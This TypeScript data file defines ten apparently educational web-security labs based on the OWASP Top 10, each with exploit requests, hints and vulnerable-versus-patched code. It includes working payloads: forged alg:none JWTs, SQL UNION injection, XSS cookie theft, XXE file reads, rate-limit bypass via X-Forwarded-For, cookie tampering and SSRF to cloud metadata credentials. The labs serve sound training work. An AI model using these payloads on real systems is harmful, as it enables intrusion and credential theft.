import { signJwtToken } from './crypto-codec';
import { LabDefinition } from './types';

// Real cryptographically valid HS256 viewer token signed with weak secret "secret123"
export const GUEST_WEAK_JWT = signJwtToken(
  { alg: 'HS256', typ: 'JWT' },
  { sub: 'rakesh', role: 'viewer', iat: 1735200000 },
  'secret123'
);

// Forged alg:none JWT: {"alg":"none","typ":"JWT"}.{"sub":"rakesh","role":"admin"}.
export const FORGED_ALG_NONE_JWT =
  'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJyYWtlc2giLCJyb2xlIjoiYWRtaW4ifQ.';

// Unsigned Base64 serialized session cookie: {"user":"rakesh","plan":"free","isAdmin":false}
export const BASELINE_SERIALIZED_COOKIE =
  'eyJ1c2VyIjoicmFrZXNoIiwicGxhbiI6ImZyZWUiLCJpc0FkbWluIjpmYWxzZX0=';

// Tampered Base64 serialized session cookie: {"user":"rakesh","plan":"enterprise","isAdmin":true}
export const TAMPERED_SERIALIZED_COOKIE =
  'eyJ1c2VyIjoicmFrZXNoIiwicGxhbiI6ImVudGVycHJpc2UiLCJpc0FkbWluIjp0cnVlfQ==';

export const LABS_CATALOG: LabDefinition[] = [
  {
    id: 'idor-billing',
    order: 1,
    owaspCode: 'A01',
    owaspName: 'Broken Access Control',
    difficulty: 'Apprentice',
    title: 'Horizontal & Executive IDOR on Billing Invoices',
    targetAppName: 'FinVault Billing Portal',
    objective:
      'Access CFO Elena Vance’s confidential wire invoice (#1001) while authenticated as regular customer Rakesh (#1042) to capture the flag.',
    briefing:
      'FinVault fetches invoice records directly by numeric primary key from the URL path without verifying that the authenticated session owns the requested invoice.',
    baselineRequest: {
      method: 'GET',
      path: '/api/target/idor/invoices/1042',
      headers: {
        'X-Session-User': 'rakesh',
        Accept: 'application/json',
      },
      body: '',
    },
    exploitRequest: {
      method: 'GET',
      path: '/api/target/idor/invoices/1001',
      headers: {
        'X-Session-User': 'rakesh',
        Accept: 'application/json',
      },
      body: '',
    },
    hints: [
      {
        level: 1,
        title: 'Inspect the numeric invoice identifier',
        detail:
          'Your account owns invoices #1042 and #1043. Notice sequential numeric IDs in /api/target/idor/invoices/:id—what happens if you decrement toward 1001?',
      },
      {
        level: 2,
        title: 'Fetch executive invoice #1001 in Repeater',
        detail:
          'Change the URL path to /api/target/idor/invoices/1001 while keeping X-Session-User: rakesh and send the request.',
        repeaterPreset: {
          method: 'GET',
          path: '/api/target/idor/invoices/1001',
          headers: { 'X-Session-User': 'rakesh', Accept: 'application/json' },
          body: '',
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/idor-billing.ts',
      cwe: 'CWE-639: Authorization Bypass Through User-Controlled Key',
      remediationSummary:
        'Scope every object query by both resource ID and the authenticated principal ID (owner_user) on the server.',
      vulnerableCode: `// [VULNERABLE] Looks up invoice solely by user-supplied path parameter
const invoice = db
  .prepare('SELECT * FROM invoices WHERE id = ?')
  .get(Number(req.params.id));

return res.json({ invoice });`,
      patchedCode: `// [PATCHED] Enforces object-level ownership inside the SQL predicate
const invoice = db
  .prepare('SELECT * FROM invoices WHERE id = ? AND owner_user = ?')
  .get(Number(req.params.id), currentUser);

if (!invoice) {
  return res.status(403).json({ error: 'Access denied: invoice ownership mismatch.' });
}`,
    },
  },
  {
    id: 'jwt-forgery',
    order: 2,
    owaspCode: 'A02',
    owaspName: 'Cryptographic Failures',
    difficulty: 'Practitioner',
    title: 'JWT "alg: none" & Weak HMAC Secret Elevation',
    targetAppName: 'CloudKey IAM Vault',
    objective:
      'Forge an administrator JWT ("role": "admin") by exploiting either unverified "alg": "none" tokens or the weak signing key ("secret123") to read /api/target/jwt/vault.',
    briefing:
      'CloudKey trusts the "alg" header inside incoming Bearer JWTs and signs HS256 tokens using a weak dictionary secret ("secret123"). Open Security Tools → JWT Inspector to decode and forge an admin token.',
    baselineRequest: {
      method: 'GET',
      path: '/api/target/jwt/vault',
      headers: {
        Authorization: `Bearer ${GUEST_WEAK_JWT}`,
        Accept: 'application/json',
      },
      body: '',
    },
    exploitRequest: {
      method: 'GET',
      path: '/api/target/jwt/vault',
      headers: {
        Authorization: `Bearer ${FORGED_ALG_NONE_JWT}`,
        Accept: 'application/json',
      },
      body: '',
    },
    hints: [
      {
        level: 1,
        title: 'Decode the Bearer token in Security Tools → JWT Inspector',
        detail:
          'Open Security Tools → JWT Inspector. Notice payload {"sub":"rakesh","role":"viewer"}. In vulnerable JWT parsers, setting header {"alg":"none","typ":"JWT"} with an empty signature (trailing dot) skips HMAC verification.',
      },
      {
        level: 2,
        title: 'Send forged alg:none admin token',
        detail:
          'Replace Authorization with Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJyYWtlc2giLCJyb2xlIjoiYWRtaW4ifQ. (note the trailing dot) or sign {"role":"admin"} with secret123.',
        repeaterPreset: {
          method: 'GET',
          path: '/api/target/jwt/vault',
          headers: {
            Authorization: `Bearer ${FORGED_ALG_NONE_JWT}`,
            Accept: 'application/json',
          },
          body: '',
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/jwt-vault.ts',
      cwe: 'CWE-347: Improper Verification of Cryptographic Signature',
      remediationSummary:
        'Hardcode an explicit server-side algorithm allowlist (["HS256"]) so "alg: none" is rejected, and enforce high-entropy 256-bit signing keys.',
      vulnerableCode: `// [VULNERABLE] Trusts token-supplied header.alg & weak secret
const header = JSON.parse(base64UrlDecode(rawHeader));
if (header.alg === 'none') {
  return JSON.parse(base64UrlDecode(rawPayload));
}
verifyHmacSha256(rawHeader + '.' + rawPayload, sig, 'secret123');`,
      patchedCode: `// [PATCHED] Rejects alg !== 'HS256' and verifies 256-bit server secret with timingSafeEqual
if (header.alg !== 'HS256' || !rawSig) {
  throw new Error('Unsupported or unauthenticated JWT algorithm');
}
const expected = hmacSha256(rawHeader + '.' + rawPayload, STRONG_256BIT_SECRET);
if (!crypto.timingSafeEqual(Buffer.from(rawSig), Buffer.from(expected))) {
  throw new Error('Invalid JWT signature');
}`,
    },
  },
  {
    id: 'sqli-union',
    order: 3,
    owaspCode: 'A03',
    owaspName: 'Injection (SQLi)',
    difficulty: 'Apprentice',
    title: 'SQL Injection UNION Schema Exfiltration',
    targetAppName: 'Northwind Relic Catalog',
    objective:
      'Exploit string-concatenated SQL in the category filter to perform a 4-column UNION SELECT against staff_users and extract the admin secret flag.',
    briefing:
      'The product filter runs against an isolated in-memory SQLite database using raw template-string interpolation: SELECT id, name, category, price FROM products WHERE category = \'...\' AND released = 1.',
    baselineRequest: {
      method: 'GET',
      path: '/api/target/sqli/products?category=Hardware',
      headers: { Accept: 'application/json' },
      body: '',
    },
    exploitRequest: {
      method: 'GET',
      path: "/api/target/sqli/products?category=Hardware' UNION SELECT id, username, api_secret, 1337 FROM staff_users --",
      headers: { Accept: 'application/json' },
      body: '',
    },
    hints: [
      {
        level: 1,
        title: 'Determine column count & hidden tables',
        detail:
          "Test Hardware' OR 1=1 -- first to reveal unreleased items. The SELECT returns 4 columns (id, name, category, price). The staff credentials live in staff_users (id, username, api_secret, role).",
      },
      {
        level: 2,
        title: 'Execute 4-column UNION SELECT against staff_users',
        detail:
          "Inject Hardware' UNION SELECT id, username, api_secret, 1337 FROM staff_users -- into the category query parameter.",
        repeaterPreset: {
          method: 'GET',
          path: "/api/target/sqli/products?category=Hardware' UNION SELECT id, username, api_secret, 1337 FROM staff_users --",
          headers: { Accept: 'application/json' },
          body: '',
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/sqli-catalog.ts',
      cwe: 'CWE-89: Improper Neutralization of Special Elements used in an SQL Command',
      remediationSummary:
        'Use parameterized prepared statements (?) so user input is bound strictly as a scalar value, never parsed as SQL syntax.',
      vulnerableCode: `// [VULNERABLE] Raw string interpolation lets quotes break out of literal context
const sql = \`SELECT id, name, category, price FROM products
             WHERE category = '\${category}' AND released = 1\`;
const rows = sqliteDb.prepare(sql).all();`,
      patchedCode: `// [PATCHED] Parameterized prepared statement binds category safely
const stmt = sqliteDb.prepare(
  'SELECT id, name, category, price FROM products WHERE category = ? AND released = 1'
);
const rows = stmt.all(category);`,
    },
  },
  {
    id: 'xss-dom-sink',
    order: 4,
    owaspCode: 'A03',
    owaspName: 'Injection (XSS)',
    difficulty: 'Apprentice',
    title: 'Stored HTML Sink XSS & Admin Cookie Exfiltration',
    targetAppName: 'PulseMart Review Wall',
    objective:
      'Post a product review containing an executable HTML event handler (e.g. <img src=x onerror=alert(document.cookie)>) to hijack the simulated moderator cookie.',
    briefing:
      'PulseMart renders customer reviews straight into an unsanitized innerHTML sink inside the moderator preview pane. In Vulnerable Mode, our isolated victim sandbox executes event handlers and exposes the moderator session cookie.',
    baselineRequest: {
      method: 'POST',
      path: '/api/target/xss/reviews',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ author: 'Rakesh', comment: 'Solid mechanical keyboard build!' }, null, 2),
    },
    exploitRequest: {
      method: 'POST',
      path: '/api/target/xss/reviews',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(
        {
          author: 'Rakesh',
          comment: '<img src="x" onerror="alert(document.cookie)">',
        },
        null,
        2
      ),
    },
    hints: [
      {
        level: 1,
        title: 'Test HTML markup & inline event handlers',
        detail:
          'Browsers do not execute <script> tags inserted via innerHTML, so attackers use event handlers such as <img src="x" onerror="..."> or <svg onload="...">.',
      },
      {
        level: 2,
        title: 'Trigger moderator cookie disclosure',
        detail:
          'Submit {"author":"Rakesh","comment":"<img src=\\"x\\" onerror=\\"alert(document.cookie)\\">"} to fire inside the isolated moderator preview.',
        repeaterPreset: {
          method: 'POST',
          path: '/api/target/xss/reviews',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(
            { author: 'Rakesh', comment: '<img src="x" onerror="alert(document.cookie)">' },
            null,
            2
          ),
        },
      },
    ],
    codeDiff: {
      fileLabel: 'src/ui/sanitizer.ts & server/targets/xss-reviews.ts',
      cwe: 'CWE-79: Improper Neutralization of Input During Web Page Generation',
      remediationSummary:
        'Sanitize untrusted HTML on the server and insert on the client using the native Sanitizer API (el.setHTML) with a DOMPurify allowlist fallback.',
      vulnerableCode: `// [VULNERABLE] Raw innerHTML injection executes inline on* event handlers
reviewNode.innerHTML = review.comment;`,
      patchedCode: `// [PATCHED] Native Sanitizer API setHTML() + strict DOMPurify fallback
if ('setHTML' in Element.prototype) {
  reviewNode.setHTML(review.comment, { sanitizer: { elements: ['b', 'i', 'em', 'strong', 'code'] } });
} else {
  reviewNode.innerHTML = DOMPurify.sanitize(review.comment, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'code', '#text'],
    ALLOWED_ATTR: [],
    ALLOW_ARIA_ATTR: false,
    ALLOW_DATA_ATTR: false,
    KEEP_CONTENT: false,
  });
}`,
    },
  },
  {
    id: 'logic-checkout',
    order: 5,
    owaspCode: 'A04',
    owaspName: 'Insecure Design',
    difficulty: 'Practitioner',
    title: 'Business Logic Negative Add-On Quantity Bypass',
    targetAppName: 'RigForge Hardware Store',
    objective:
      'Purchase the $500 "Pentest Workstation" using only your $50 wallet balance by abusing signed integer arithmetic on the optional cable add-on quantity.',
    briefing:
      'RigForge computes cart total as (rigQty * 500) + (cablePackQty * 50). The frontend UI clamps quantities to >= 0, but the backend API trusts raw JSON numbers.',
    baselineRequest: {
      method: 'POST',
      path: '/api/target/logic/checkout',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ rigQty: 1, cablePackQty: 1 }, null, 2),
    },
    exploitRequest: {
      method: 'POST',
      path: '/api/target/logic/checkout',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ rigQty: 1, cablePackQty: -9 }, null, 2),
    },
    hints: [
      {
        level: 1,
        title: 'Look at how line-item subtotals add together',
        detail:
          '1 Workstation = $500, and each Cable Pack = $50. Your wallet holds $50. What happens if cablePackQty is negative (e.g. -9) while rigQty remains 1?',
      },
      {
        level: 2,
        title: 'Submit negative cablePackQty in Repeater',
        detail:
          'Send {"rigQty": 1, "cablePackQty": -9} so the computed cart total becomes $500 + (-$450) = $50 (>= $1 and within your $50 balance!).',
        repeaterPreset: {
          method: 'POST',
          path: '/api/target/logic/checkout',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ rigQty: 1, cablePackQty: -9 }, null, 2),
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/logic-checkout.ts',
      cwe: 'CWE-840: Business Logic Errors (Improper Input Range Invariant)',
      remediationSummary:
        'Enforce domain invariants (integer quantities >= 0, rigQty >= 1) on the server before computing financial totals.',
      vulnerableCode: `// [VULNERABLE] Accepts negative add-on quantities that subtract from main item price
const total = rigQty * 500 + cablePackQty * 50;
if (rigQty >= 1 && total > 0 && total <= walletBalance) {
  return fulfillOrder();
}`,
      patchedCode: `// [PATCHED] Validates strict non-negative integer domain bounds per line item
if (!Number.isInteger(rigQty) || rigQty < 1 || !Number.isInteger(cablePackQty) || cablePackQty < 0) {
  return res.status(400).json({ error: 'Line-item quantities must be non-negative integers.' });
}`,
    },
  },
  {
    id: 'misconfig-debug',
    order: 6,
    owaspCode: 'A05',
    owaspName: 'Security Misconfiguration',
    difficulty: 'Apprentice',
    title: 'Exposed Actuator Environment & Debug Header Leak',
    targetAppName: 'Nexus API Gateway',
    objective:
      'Discover and query the unauthenticated diagnostic endpoint or debug header on Nexus API Gateway to extract the leaked production secret.',
    briefing:
      'A staging configuration left verbose diagnostic headers enabled on /api/target/misconfig/status (pointing to an internal actuator endpoint) and honors X-Nexus-Debug: true.',
    baselineRequest: {
      method: 'GET',
      path: '/api/target/misconfig/status',
      headers: { Accept: 'application/json' },
      body: '',
    },
    exploitRequest: {
      method: 'GET',
      path: '/api/target/misconfig/actuator/env',
      headers: { 'X-Nexus-Debug': 'true', Accept: 'application/json' },
      body: '',
    },
    hints: [
      {
        level: 1,
        title: 'Inspect response headers on /api/target/misconfig/status',
        detail:
          'Send the baseline request in Security Tools → HTTP Repeater and inspect the response headers—look for X-Debug-Endpoint and X-Debug-Header-Hint leaked by the gateway.',
      },
      {
        level: 2,
        title: 'Query the exposed actuator env dump',
        detail:
          'Request GET /api/target/misconfig/actuator/env (or pass header X-Nexus-Debug: true) to dump the gateway environment variables.',
        repeaterPreset: {
          method: 'GET',
          path: '/api/target/misconfig/actuator/env',
          headers: { 'X-Nexus-Debug': 'true', Accept: 'application/json' },
          body: '',
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/misconfig-gateway.ts',
      cwe: 'CWE-215: Insertion of Sensitive Information Into Debugging Code',
      remediationSummary:
        'Disable actuator/env dumps outside authenticated local development, strip internal X-Debug headers, and never serialize process secrets.',
      vulnerableCode: `// [VULNERABLE] Exposes /actuator/env & honors client-supplied debug header
res.setHeader('X-Debug-Endpoint', '/api/target/misconfig/actuator/env');
if (req.path.endsWith('/actuator/env') || req.headers['x-nexus-debug'] === 'true') {
  return res.json({ env: SIMULATED_PROD_ENV });
}`,
      patchedCode: `// [PATCHED] Diagnostic endpoints disabled; minimal health payload only
if (req.path.endsWith('/actuator/env')) {
  return res.status(404).json({ error: 'Not Found' });
}
return res.json({ service: 'nexus-gateway', healthy: true });`,
    },
  },
  {
    id: 'xxe-invoice',
    order: 7,
    owaspCode: 'A05',
    owaspName: 'XML External Entities (XXE)',
    difficulty: 'Practitioner',
    title: 'XXE External Entity Virtual File Disclosure',
    targetAppName: 'LedgerXML Supplier ERP',
    objective:
      'Define an external XML entity referencing file:///etc/pwnacademy/flag.txt (in the isolated virtual filesystem) and reflect it inside <vendorName>.',
    briefing:
      'LedgerXML parses uploaded supplier XML manifests with external DTD entity expansion enabled against a sandboxed virtual Linux filesystem (/etc/passwd, /etc/pwnacademy/flag.txt).',
    baselineRequest: {
      method: 'POST',
      path: '/api/target/xxe/import',
      headers: { 'Content-Type': 'application/xml' },
      body: `<?xml version="1.0" encoding="UTF-8"?>\n<invoice>\n  <vendorName>Acme Microsystems</vendorName>\n  <amount>2400</amount>\n</invoice>`,
    },
    exploitRequest: {
      method: 'POST',
      path: '/api/target/xxe/import',
      headers: { 'Content-Type': 'application/xml' },
      body: `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE invoice [\n  <!ENTITY xxe SYSTEM "file:///etc/pwnacademy/flag.txt">\n]>\n<invoice>\n  <vendorName>&xxe;</vendorName>\n  <amount>2400</amount>\n</invoice>`,
    },
    hints: [
      {
        level: 1,
        title: 'Declare a custom DOCTYPE with a SYSTEM entity',
        detail:
          'Test <!DOCTYPE invoice [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]> first and reference &xxe; inside <vendorName>&xxe;</vendorName>.',
      },
      {
        level: 2,
        title: 'Read /etc/pwnacademy/flag.txt via &xxe;',
        detail:
          'Point the SYSTEM URI to file:///etc/pwnacademy/flag.txt and echo &xxe; inside <vendorName>.',
        repeaterPreset: {
          method: 'POST',
          path: '/api/target/xxe/import',
          headers: { 'Content-Type': 'application/xml' },
          body: `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE invoice [\n  <!ENTITY xxe SYSTEM "file:///etc/pwnacademy/flag.txt">\n]>\n<invoice>\n  <vendorName>&xxe;</vendorName>\n  <amount>2400</amount>\n</invoice>`,
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/xxe-importer.ts',
      cwe: 'CWE-611: Improper Restriction of XML External Entity Reference',
      remediationSummary:
        'Forbid DOCTYPE and ENTITY declarations completely in untrusted XML parsers (or prefer JSON schemas for structured data ingestion).',
      vulnerableCode: `// [VULNERABLE] Expands <!DOCTYPE ... <!ENTITY name SYSTEM "file://...">>
const expandedXml = resolveExternalSystemEntities(rawXml, VIRTUAL_FS);
const vendor = extractTag(expandedXml, 'vendorName');`,
      patchedCode: `// [PATCHED] Rejects any XML payload containing DOCTYPE or ENTITY declarations
if (/<!DOCTYPE|<!ENTITY/i.test(rawXml)) {
  return res.status(400).json({
    error: 'XML DTD and external entity declarations are prohibited.',
  });
}`,
    },
  },
  {
    id: 'auth-ratelimit',
    order: 8,
    owaspCode: 'A07',
    owaspName: 'Identification & Auth Failures',
    difficulty: 'Practitioner',
    title: 'X-Forwarded-For Rate-Limit Bypass & OTP Brute-Force',
    targetAppName: 'Sentinel SOC Console',
    objective:
      'Bypass the 3-attempt IP lockout by spoofing X-Forwarded-For while testing the 2-digit emergency recovery code (10–25) for user "soc_lead".',
    briefing:
      'Sentinel locks out an IP after 3 failed 2-digit MFA recovery attempts, but blindly trusts the first IP in the client-supplied X-Forwarded-For header—and leaks whether the username exists.',
    baselineRequest: {
      method: 'POST',
      path: '/api/target/auth/verify-otp',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-For': '203.0.113.10',
      },
      body: JSON.stringify({ username: 'soc_lead', otpCode: '10' }, null, 2),
    },
    exploitRequest: {
      method: 'POST',
      path: '/api/target/auth/verify-otp',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-For': '198.51.100.77',
      },
      body: JSON.stringify({ username: 'soc_lead', otpCode: '19' }, null, 2),
    },
    hints: [
      {
        level: 1,
        title: 'Rotate X-Forwarded-For in Security Tools',
        detail:
          'Notice after 3 wrong guesses from 203.0.113.10 you receive 429 Too Many Requests. Changing X-Forwarded-For to any fresh IP resets the counter! The valid OTP for soc_lead is between 15 and 21.',
      },
      {
        level: 2,
        title: 'Spoof X-Forwarded-For with OTP "19"',
        detail:
          'Set X-Forwarded-For to a fresh IP (e.g. 198.51.100.77) and submit {"username":"soc_lead","otpCode":"19"} in HTTP Repeater (or run the Rate-Limit Header Policy Tester in Security Tools → Encoders, IP & Rate-Limit Utils).',
        repeaterPreset: {
          method: 'POST',
          path: '/api/target/auth/verify-otp',
          headers: {
            'Content-Type': 'application/json',
            'X-Forwarded-For': '198.51.100.77',
          },
          body: JSON.stringify({ username: 'soc_lead', otpCode: '19' }, null, 2),
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/auth-otp.ts',
      cwe: 'CWE-307: Improper Restriction of Excessive Authentication Attempts',
      remediationSummary:
        'Key MFA attempt limits on the target account ID (plus trusted socket IP, never untrusted X-Forwarded-For) and invalidate the OTP after 3 failures.',
      vulnerableCode: `// [VULNERABLE] Trusts client-spoofable X-Forwarded-For header for rate-limit key
const clientIp = String(req.headers['x-forwarded-for'] || req.ip);
if (failedAttemptsByIp.get(clientIp) >= 3) {
  return res.status(429).json({ error: 'IP locked out' });
}`,
      patchedCode: `// [PATCHED] Locks the target account itself after 3 failed OTP attempts
const accountAttempts = failedAttemptsByAccount.get(username) ?? 0;
if (accountAttempts >= 3) {
  return res.status(429).json({ error: 'OTP invalidated due to repeated failures. Re-authenticate.' });
}`,
    },
  },
  {
    id: 'integrity-cookie',
    order: 9,
    owaspCode: 'A08',
    owaspName: 'Software & Data Integrity',
    difficulty: 'Practitioner',
    title: 'Unsigned Base64 Serialized Session Cookie Tampering',
    targetAppName: 'OrbitCRM Admin Export',
    objective:
      'Decode the unsigned Base64 session cookie (pa_session), escalate "isAdmin" to true, and invoke /api/target/integrity/export.',
    briefing:
      'OrbitCRM serializes session state as raw Base64 JSON inside Cookie: pa_session=... without an HMAC signature or server-side session lookup.',
    baselineRequest: {
      method: 'GET',
      path: '/api/target/integrity/export',
      headers: {
        Cookie: `pa_session=${BASELINE_SERIALIZED_COOKIE}`,
        Accept: 'application/json',
      },
      body: '',
    },
    exploitRequest: {
      method: 'GET',
      path: '/api/target/integrity/export',
      headers: {
        Cookie: `pa_session=${TAMPERED_SERIALIZED_COOKIE}`,
        Accept: 'application/json',
      },
      body: '',
    },
    hints: [
      {
        level: 1,
        title: 'Base64-decode pa_session in Security Tools',
        detail:
          'Paste eyJ1c2VyIjoicmFrZXNoIiwicGxhbiI6ImZyZWUiLCJpc0FkbWluIjpmYWxzZX0= into Security Tools → Encoders, IP & Rate-Limit Utils—it decodes to {"user":"rakesh","plan":"free","isAdmin":false}.',
      },
      {
        level: 2,
        title: 'Re-encode {"user":"rakesh","plan":"enterprise","isAdmin":true}',
        detail:
          'Encode the modified JSON back to Base64 and send Cookie: pa_session=eyJ1c2VyIjoicmFrZXNoIiwicGxhbiI6ImVudGVycHJpc2UiLCJpc0FkbWluIjp0cnVlfQ==.',
        repeaterPreset: {
          method: 'GET',
          path: '/api/target/integrity/export',
          headers: {
            Cookie: `pa_session=${TAMPERED_SERIALIZED_COOKIE}`,
            Accept: 'application/json',
          },
          body: '',
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/integrity-session.ts',
      cwe: 'CWE-565: Reliance on Cookies without Validation and Integrity Checking',
      remediationSummary:
        'Store opaque random session IDs backed by server-side state, or append and verify a cryptographic HMAC-SHA256 tag before deserializing.',
      vulnerableCode: `// [VULNERABLE] Deserializes untrusted Base64 cookie with zero integrity check
const session = JSON.parse(Buffer.from(rawCookie, 'base64').toString('utf8'));
if (session.isAdmin === true) {
  return res.json({ exportFlag: FLAG });
}`,
      patchedCode: `// [PATCHED] Verifies detached HMAC-SHA256 signature (payload.mac) before JSON.parse
const [payloadB64, mac] = rawCookie.split('.');
if (!mac || !verifyCookieHmac(payloadB64, mac, COOKIE_SECRET)) {
  return res.status(401).json({ error: 'Tampered or unsigned session cookie rejected.' });
}`,
    },
  },
  {
    id: 'ssrf-imds',
    order: 10,
    owaspCode: 'A10',
    owaspName: 'Server-Side Request Forgery',
    difficulty: 'Expert',
    title: 'SSRF Cloud Metadata (169.254.169.254) Blacklist Bypass',
    targetAppName: 'HookShot Webhook Previewer',
    objective:
      'Bypass the naive string blacklist blocking "169.254.169.254" and "localhost" (using hex IP 0xa9fea9fe, decimal IP 2852039166, or 127.1) to fetch simulated IAM credentials at /latest/meta-data/iam/security-credentials/prod-admin.',
    briefing:
      'HookShot fetches remote webhook previews inside a simulated internal cloud network. A regex string filter blocks literal "169.254.169.254" and "127.0.0.1", but alternative IPv4 encodings resolve to the exact same link-local metadata host!',
    baselineRequest: {
      method: 'POST',
      path: '/api/target/ssrf/fetch',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ url: 'https://cdn.partner.local/status.json' }, null, 2),
    },
    exploitRequest: {
      method: 'POST',
      path: '/api/target/ssrf/fetch',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(
        { url: 'http://0xa9fea9fe/latest/meta-data/iam/security-credentials/prod-admin' },
        null,
        2
      ),
    },
    hints: [
      {
        level: 1,
        title: 'Convert 169.254.169.254 into Hex or Decimal IPv4 representation',
        detail:
          'Standard WHATWG/OS URL parsers normalize hex IPv4 0xa9fea9fe (169=0xa9, 254=0xfe) and decimal 2852039166 directly to 169.254.169.254! Use the IPv4 Alternate Format Converter in Security Tools → Encoders, IP & Rate-Limit Utils.',
      },
      {
        level: 2,
        title: 'Request http://0xa9fea9fe/latest/meta-data/iam/security-credentials/prod-admin',
        detail:
          'Send {"url":"http://0xa9fea9fe/latest/meta-data/iam/security-credentials/prod-admin"} (or http://127.1/internal/admin) to bypass the naive substring blocklist.',
        repeaterPreset: {
          method: 'POST',
          path: '/api/target/ssrf/fetch',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(
            { url: 'http://0xa9fea9fe/latest/meta-data/iam/security-credentials/prod-admin' },
            null,
            2
          ),
        },
      },
    ],
    codeDiff: {
      fileLabel: 'server/targets/ssrf-previewer.ts',
      cwe: 'CWE-918: Server-Side Request Forgery (SSRF)',
      remediationSummary:
        'Never rely on string blacklists for SSRF; parse the URL with WHATWG URL, canonicalize the resolved IP, block all link-local/loopback/RFC-1918 CIDRs, and enforce an explicit hostname allowlist.',
      vulnerableCode: `// [VULNERABLE] String blacklist misses 0xa9fea9fe, 2852039166, 127.1, [::1]
if (rawUrl.includes('169.254.169.254') || rawUrl.includes('localhost') || rawUrl.includes('127.0.0.1')) {
  return res.status(403).json({ error: 'Blocked internal host string' });
}
return simulatedInternalFetch(new URL(rawUrl));`,
      patchedCode: `// [PATCHED] Canonical URL parse + strict HTTPS hostname allowlist
const parsed = new URL(rawUrl);
const ALLOWED_HOSTS = new Set(['cdn.partner.local', 'status.partner.local']);
if (parsed.protocol !== 'https:' || !ALLOWED_HOSTS.has(parsed.hostname)) {
  return res.status(403).json({ error: 'Outbound host not in strict allowlist.' });
}`,
    },
  },
];
